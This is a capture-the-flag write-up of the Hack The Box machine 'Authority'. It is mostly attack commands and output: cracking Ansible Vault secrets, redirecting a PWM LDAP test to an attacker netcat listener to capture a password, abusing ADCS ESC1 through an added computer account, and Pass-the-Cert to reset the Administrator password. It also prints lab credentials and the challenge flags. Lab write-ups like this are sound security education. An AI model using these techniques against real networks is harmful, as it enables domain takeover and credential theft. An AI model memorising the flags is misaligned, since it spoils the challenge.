---
title: "Authority — Hack The Box"
date: 2026-12-22
draft: false
tags: ["windows", "active-directory", "adcs", "esc1", "ldap", "ansible-vault", "credential-reuse", "password-cracking", "machine-account-quota", "pass-the-cert"]
difficulty: ["medium"]
platform: ["hackthebox"]
categories: ["writeups"]
summary: "Authority is a fully unauthenticated Active Directory box. An exposed Ansible role on an SMB share hides Vault-encrypted credentials for a PWM password-manager app, whose LDAP configuration page can be redirected to an attacker-controlled listener to capture a service account's password in the clear. From there, MachineAccountQuota abuse unlocks an ADCS ESC1 template restricted to Domain Computers, and a PKINIT failure is bypassed with Pass-the-Cert over LDAPS."
ShowToc: true
TocOpen: false
cover:
  image: "00-card.png"
  alt: "Authority — Hack The Box"
  relative: true
---

| | |
|---|---|
| **Platform** | Hack The Box |
| **Difficulty** | Medium |
| **OS** | Windows (Active Directory) |
| **Domain** | authority.htb |
| **Key techniques** | Exposed Ansible automation on SMB, Ansible Vault cracking, PWM password-manager abuse, LDAP config redirection for plaintext credential capture, MachineAccountQuota, ADCS ESC1, PKINIT failure → Pass-the-Cert (LDAPS/Schannel), direct LDAP password reset |

---

## TL;DR

Authority starts fully unauthenticated — no foothold creds at all. An SMB
share exposes an Ansible automation role whose defaults file hides three
**Ansible Vault**-encrypted values; cracking the vault password with `john`
and decrypting them recovers credentials for **PWM** (an LDAP-backed
password self-service app) running on 8443/tcp. Logging into PWM's
**Configuration Editor**, its LDAP connection settings can be repointed at
an attacker-controlled `nc` listener — clicking "Test LDAP Profile" makes
PWM send a plaintext LDAP simple bind containing a real service account's
password, `svc_ldap`, straight into the listener. That account's group
membership flags **ADCS** as relevant, and `certipy` finds a vulnerable
**ESC1** template whose enrollment rights are restricted to `Domain
Computers` — a limit that **MachineAccountQuota** sidesteps by adding a
new computer account to the domain. The resulting certificate authenticates
as Administrator, but regular **PKINIT** fails with
`KDC_ERR_PADATA_TYPE_NOSUPP` — worked around with certipy's **Pass-the-Cert**
(`-ldap-shell`), which authenticates over LDAPS/Schannel instead of
Kerberos and allows resetting Administrator's password directly.

---

## Enumeration

```bash
sudo nmap -p- -A -T4 10.129.229.56
```

![full TCP port scan — standard AD DC ports plus 80/tcp IIS and an unusual 8443/tcp Tomcat](01-nmap-full-p1.png)

![scan continued — 5985/tcp WinRM, 8443/tcp Apache Tomcat, 9389/tcp ADWS](02-nmap-full-p2.png)

A standard Domain Controller port set — Kerberos, LDAP, SMB, WinRM, RPC —
plus two extras: **80/tcp** (empty IIS default page) and **8443/tcp**
(**Apache Tomcat**), which is unusual to find on a DC and immediately
stands out as the most interesting attack surface.

The LDAP certificate's Subject Alternative Name is also worth a second
look:

```
Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp,
DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
```

Three different spellings of the domain show up at once — `authority.htb`
(the nmap-resolved domain), `htb.corp`/`authority.htb.corp` (from the
cert), and `HTB` (the NetBIOS name). This dual/overlapping naming turns
out to matter later, during the PKINIT failure.

### Port 8443 — PWM Password Self Service

```
https://10.129.229.56:8443/pwm/private/config/login
```

![PWM Configuration Manager login page, unauthenticated — leaks a "Previous Authentications" history](03-pwm-config-login-history.png)

Reachable without any credentials at all: a **PWM** (Password Self
Service) instance, with a separate **Configuration Manager** behind its
own standalone "Configuration Password" (not a username/password pair).
Even before authenticating, the page's authentication history leaks a
real LDAP identity:

```
CN=svc_pwm,CN=Users,DC=htb,DC=corp
```

![the same page's "Previous Failed Authentications" table](04-pwm-failed-auth-history.png)

### SMB enumeration (anonymous / null session)

```bash
smbclient -L //10.129.229.56
```

![smbclient -L — anonymous listing of ADMIN$, C$, Department Shares, Development, IPC$, NETLOGON, SYSVOL](05-smbclient-list-shares.png)

Shares: `ADMIN$`, `C$`, `Department Shares`, `Development`, `IPC$`,
`NETLOGON`, `SYSVOL`. `Development` stands out as non-default.

```bash
smbclient //10.129.229.56/'Development' -N -c "prompt OFF; recurse ON; cd Automation/Ansible; mget *"
```

![recursively pulling the Development share's Automation/Ansible tree — ADCS, LDAP, PWM, SHARE roles](06-smbclient-mget-ansible.png)

An entire set of **Ansible roles** (`ADCS`, `LDAP`, `PWM`, `SHARE`) —
infrastructure-as-code for standing up exactly the services seen in the
nmap scan.

### A dead-end first: hardcoded Tomcat credentials

Grepping the downloaded roles for anything password-shaped turns up a
Jinja2 template with plaintext Tomcat Manager credentials, baked
straight into the role instead of being templated from a variable:

```bash
grep -r "pass" --include="*.j2" .
```

![PWM/templates/tomcat-users.xml.j2 — hardcoded admin and robot Tomcat Manager credentials](07-tomcat-users-grep.png)

```
admin:T0mc@tAdm1n  (roles="manager-gui")
robot:T0mc@tR00t   (roles="manager-script")
```

These are Tomcat Manager credentials, not PWM application credentials,
but PWM's own login form is sitting right there — worth a blind try
against it before assuming they're a dead end:

![trying admin:T0mc@tAdm1n against PWM's regular "Please Sign in" form](08-pwm-login-admin-tomcat.png)

![trying robot:T0mc@tR00t against the same form](09-pwm-login-robot-tomcat.png)

![Error 5017 — Directory unavailable: the LDAP backend can't be reached regardless of which credentials are submitted](10-pwm-error-5017.png)

Both attempts hit the same **`5017 ERROR_DIRECTORY_UNAVAILABLE`** — PWM's
backend LDAP proxy can't complete a bind at all right now (a PKIX/cert
trust failure against `ldaps://authority.authority.htb:636`), independent
of which credentials are submitted. The Tomcat creds are a dead end for
getting into PWM itself; the real way in is the **Configuration Editor**,
which doesn't depend on that LDAP connection at all.

### Ansible Vault — the real credentials

```bash
cat PWM/defaults/main.yml
```

![main.yml — three Ansible Vault-encrypted values: pwm_admin_login, pwm_admin_password, ldap_admin_password](11-pwm-main-yml-vault-blocks.png)

Three `!vault |` blocks, each starting with an
`$ANSIBLE_VAULT;1.1;AES256` header followed by indented hex on the
following lines — the indentation has to go before any vault tool will
parse it:

```bash
sed -i 's/^[[:space:]]*//' vault1.txt vault2.txt vault3.txt
```

![stripping the leading whitespace from each extracted vault block](12-vault-pass-cleanup.png)

![the cleaned-up block, ready for ansible2john](13-vault-pass-raw.png)

```bash
ansible2john vault1.txt > vault1.hash
john --wordlist=/usr/share/wordlists/rockyou.txt vault1.hash
```

![cracking vault1's hash with john](14-ansible2john-vault1-john.png)

```bash
ansible2john vault2.txt > vault2.hash
john --wordlist=/usr/share/wordlists/rockyou.txt vault2.hash
```

![vault2 cracked in 3 seconds — vault password: !@#$%^&*](15-ansible2john-vault2-cracked.png)

The three blocks all come from the same file, so the cracked password
(`!@#$%^&*`) is the **Vault password**, shared by all of them — not yet
an account password. Trying it directly against PWM's regular login as
`svc_pwm` hits the exact same backend error as before:

![svc_pwm : !@#$%^&* against the regular PWM login](16-pwm-login-svc_pwm-vaultpw.png)

![same Error 5017 — confirms the LDAP backend issue is unrelated to which credentials are correct](17-pwm-error-5017-again.png)

```bash
ansible2john vault3.txt > vault3.hash
john --wordlist=/usr/share/wordlists/rockyou.txt vault3.hash
```

![vault3 cracked with the same password, confirming it](18-ansible2john-vault3-cracked.png)

```bash
sudo apt install ansible-core
ansible-vault decrypt vault1.txt
ansible-vault decrypt vault2.txt
ansible-vault decrypt vault3.txt
```

![installing ansible-core, since the ansible-vault binary wasn't present yet](19-apt-install-ansible-core.png)

![decrypting all three vault blocks with the cracked vault password](20-ansible-vault-decrypt-all.png)

```
vault1.txt (pwm_admin_login):    svc_pwm
vault2.txt (pwm_admin_password): pWm_@dm!N_!23
vault3.txt (ldap_admin_password): DevT3st@123
```

```bash
nxc smb 10.129.229.56 -u svc_pwm -p 'DevT3st@123'
nxc winrm 10.129.229.56 -u svc_pwm -p 'DevT3st@123'
```

![svc_pwm:DevT3st@123 falls back to Guest on SMB and is rejected on WinRM](21-nxc-devtest-no-winrm.png)

`ldap_admin_password` isn't a usable domain credential here — most likely
a leftover default/test value from the Ansible role rather than this
box's actual deployed secret. `pwm_admin_password`, on the other hand, is
exactly what the **Configuration Editor**'s standalone password prompt is
asking for.

---

## Foothold — PWM Configuration Editor → LDAP redirection

```
https://10.129.229.56:8443/pwm/private/config/editor
Configuration Password: pWm_@dm!N_!23
```

![logged into the Configuration Editor with the decrypted Configuration Password](22-pwm-config-editor-login.png)

Inside, under **LDAP → LDAP Directories → default → Connection**:

![LDAP URLs (ldaps://authority.authority.htb:636) and LDAP Proxy User (CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb)](23-pwm-ldap-urls-edit.png)

The LDAP Proxy Password itself is write-only ("Value stored") — it can't
be read back directly. But the **LDAP URLs** value can be edited to point
PWM's backend at an attacker-controlled listener instead, swapping
`ldaps://` for a plain `ldap://` so the bind isn't wrapped in TLS:

```bash
# LDAP URLs changed to: ldap://<KALI_IP>:389
nc -lvnp 389
```

Clicking **"Test LDAP Profile"** in the editor makes PWM immediately
connect to the listener and perform a real LDAP simple bind — in the
clear:

![nc listener catching the LDAP simple bind — svc_ldap's password sent in plaintext](24-nc-listener-ldap-bind-capture.png)

```
Username: CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb
Password: lDaP_1n_th3_cle4r!
```

```bash
nxc smb 10.129.229.56 -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
```

![confirming the credential against SMB](25-nxc-smb-svc_ldap.png)

```bash
nxc winrm 10.129.229.56 -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
```

![nxc winrm — Pwn3d! for svc_ldap](26-nxc-winrm-svc_ldap-pwn3d.png)

---

## User Flag

```bash
evil-winrm -i 10.129.229.56 -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
```

![shell as svc_ldap — user flag and ipconfig](27-evil-winrm-svc_ldap-user-flag.png)

```
whoami
htb\svc_ldap

cat C:\Users\svc_ldap\Desktop\user.txt
6263975bd0b9cc33eb0ac244dd1180e8
```

`whoami` returns `htb\svc_ldap` — the NetBIOS domain name `HTB`, not
`authority` — the same dual-naming oddity spotted in the nmap certificate
earlier.

---

## Privilege Escalation — MachineAccountQuota → ADCS ESC1 → Pass-the-Cert

```powershell
whoami /groups
```

![whoami /groups — BUILTIN\Certificate Service DCOM Access, the signal that ADCS is in play](28-whoami-groups-cert-dcom.png)

```bash
certipy-ad find -u svc_ldap -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.229.56 -vulnerable -stdout
```

The `CorpVPN` certificate template is vulnerable to **ESC1** (Enrollee
Supplies Subject + Client Authentication EKU) — but its enrollment rights
are restricted to `AUTHORITY.HTB\Domain Computers`, not `Authenticated
Users`. `svc_ldap` is a regular user, not a computer account, so it can't
enroll directly despite being flagged by `certipy find`.

### MachineAccountQuota

By default, any domain user can add up to 10 computer accounts to the
domain (`ms-DS-MachineAccountQuota`), and a freshly-added computer account
lands automatically in `Domain Computers` — satisfying the template's
enrollment requirement:

```bash
echo 10.129.229.56 authority.authority.htb authority.htb | sudo tee -a /etc/hosts
```

![adding the CA's FQDN to /etc/hosts before talking to it by name](29-etc-hosts-authority.png)

```bash
impacket-addcomputer -computer-name 'EVILPC$' -computer-pass 'Password123!' -dc-ip 10.129.229.56 authority.htb/svc_ldap:'lDaP_1n_th3_cle4r!'
```

![adding a new computer account, EVILPC$, to the domain](30-addcomputer-evilpc.png)

### ESC1 abuse

```bash
certipy-ad req -u 'EVILPC$' -p 'Password123!' -dc-ip 10.129.229.56 -ca AUTHORITY-CA -template CorpVPN -upn administrator@authority.htb
```

![requesting a certificate as the new computer account, with an attacker-chosen UPN of administrator@authority.htb](31-certipy-req-esc1-corpvpn.png)

`administrator.pfx` — a certificate with `administrator@authority.htb`
baked into its UPN, issued because `EVILPC$` satisfies the template's
`Domain Computers` enrollment restriction.

### PKINIT failure → Pass-the-Cert

As a backup option, in case the usual PKINIT auth route didn't pan out:

```bash
git clone https://github.com/AlmondOffSec/PassTheCert
```

![cloning PassTheCert as a fallback tool](32-git-clone-passthecert.png)

The standard way to use a certificate like this is PKINIT — but it
fails outright:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.229.56
```

```
Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP (KDC has no support for padata type)
```

![researching KDC_ERR_PADATA_TYPE_NOSUPP — points at PKINIT/smart-card EKU or DC certificate issues](33-google-kdc-err-padata-nosupp.png)

Most likely tied to the box's unusual dual domain-naming setup seen
earlier (`authority.htb` vs `htb.corp` vs NetBIOS `HTB`) — the KDC isn't
happy with PKINIT pre-authentication in this configuration. Rather than
Kerberos, **Pass-the-Cert** authenticates the certificate straight to
LDAPS over Schannel (TLS client-cert auth) — no Kerberos involved at all.
Certipy has this built in via `-ldap-shell`:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.229.56 -ldap-shell
```

![Pass-the-Cert succeeds over Schannel where PKINIT failed — authenticated as u:HTB\Administrator](34-certipy-auth-ldap-shell.png)

```
Authenticated to '10.129.229.56' as: 'u:HTB\Administrator'
```

Inside the LDAP shell, `change_password` resets the real domain password
directly through the authenticated LDAP session:

```
change_password administrator 'NowePassword123!'
```

![the ldap-shell's command list, and a successful change_password against Administrator](35-ldap-shell-change-password.png)

```
Got User DN: CN=Administrator,CN=Users,DC=authority,DC=htb
Password changed successfully!
```

---

## Root Flag

```bash
evil-winrm -i 10.129.229.56 -u Administrator -p 'NowePassword123!'
```

![shell as Administrator](36-evil-winrm-administrator.png)

```powershell
cat C:\Users\Administrator\Desktop\root.txt
```

![root flag and whoami confirming htb\administrator](37-root-flag.png)

```
whoami
htb\administrator

C:\Users\Administrator\Desktop\root.txt
57de33a028587cab438e774005a1d7f9
```

**Total time:** 1h00min (20:46 → 21:46).

---

## Lessons Learned

- A fully unauthenticated AD box doesn't mean no quick enumeration paths
  — SMB null sessions and anonymous application pages (like PWM's
  unauthenticated login-history view) can leak real account names before
  a single credential is cracked.
- Infrastructure-as-code (Ansible, Terraform, etc.) pulled from a share
  is a credential goldmine even when "properly" secret-managed — Ansible
  Vault only protects the *values*, not the fact that a variable named
  `ldap_admin_password` exists and where it's used.
- A found credential pair isn't automatically "the" credential pair for
  the thing it looks like it belongs to (Tomcat creds vs. the PWM app
  login) — test it, but don't let one dead end stop the search for the
  credentials that actually matter.
- An application that lets you edit its own backend LDAP connection
  settings is an SSRF-adjacent primitive: redirecting the "test
  connection" feature at a listener you control turns a configuration
  panel into a plaintext-credential-capture tool.
- `ms-DS-MachineAccountQuota`'s default of 10 means ADCS templates
  restricted to `Domain Computers` (instead of `Authenticated Users`)
  are not actually safe from a regular low-privileged user — adding a
  throwaway computer account is enough to satisfy that restriction.
- PKINIT isn't the only way to use a certificate for authentication —
  when Kerberos pre-auth rejects it (`KDC_ERR_PADATA_TYPE_NOSUPP`),
  Pass-the-Cert over LDAPS/Schannel is a direct substitute that doesn't
  touch Kerberos at all, and can reset a password outright instead of
  just handing back an NT hash.

---

## Gotchas

- Ansible Vault blocks copy-pasted out of a YAML file keep their
  original indentation — `ansible2john` and `ansible-vault` both choke
  on that until the leading whitespace is stripped from every line
  (`sed -i 's/^[[:space:]]*//'`), while preserving the header and hex as
  separate lines.
- PWM's `5017 ERROR_DIRECTORY_UNAVAILABLE` on the regular login form
  showed up identically for every credential tried (Tomcat creds, the
  cracked vault password, decrypted LDAP creds) — it's a backend
  connectivity/cert-trust problem with the LDAP proxy, not a sign any of
  those credentials were wrong. The **Configuration Editor**'s login is
  a completely separate path that doesn't depend on that LDAP connection
  at all.
- `certipy-ad auth -pfx administrator.pfx -dc-ip <IP>` (plain, PKINIT)
  failed here with `KDC_ERR_PADATA_TYPE_NOSUPP` — a known limitation
  discussed in [certipy issue #64](https://github.com/ly4k/Certipy/issues/64),
  where the same workaround applies: Pass-the-Cert via `-ldap-shell`
  (or the standalone `PassTheCert` tool) instead of relying on Kerberos.

![GitHub — certipy issue #64, confirming the same KDC_ERR_PADATA_TYPE_NOSUPP limitation and the -ldap-shell / PassTheCert workaround](38-github-issue-padata-nosupp.png)

---

## Tools used

- `nmap`
- `smbclient`
- `ansible2john` / `john`
- `ansible-vault` (`ansible-core`)
- `nc`
- `nxc` (NetExec)
- `impacket-addcomputer`
- `certipy-ad`
- `evil-winrm`

---

**Machine:** [Hack The Box — Authority](https://www.hackthebox.com/machines/authority)

---

**Also on GitHub:** [this write-up in my security portfolio (methodology & cheat sheets)](https://github.com/debasjan/security-portfolio/blob/main/writeups/hackthebox/authority.md)
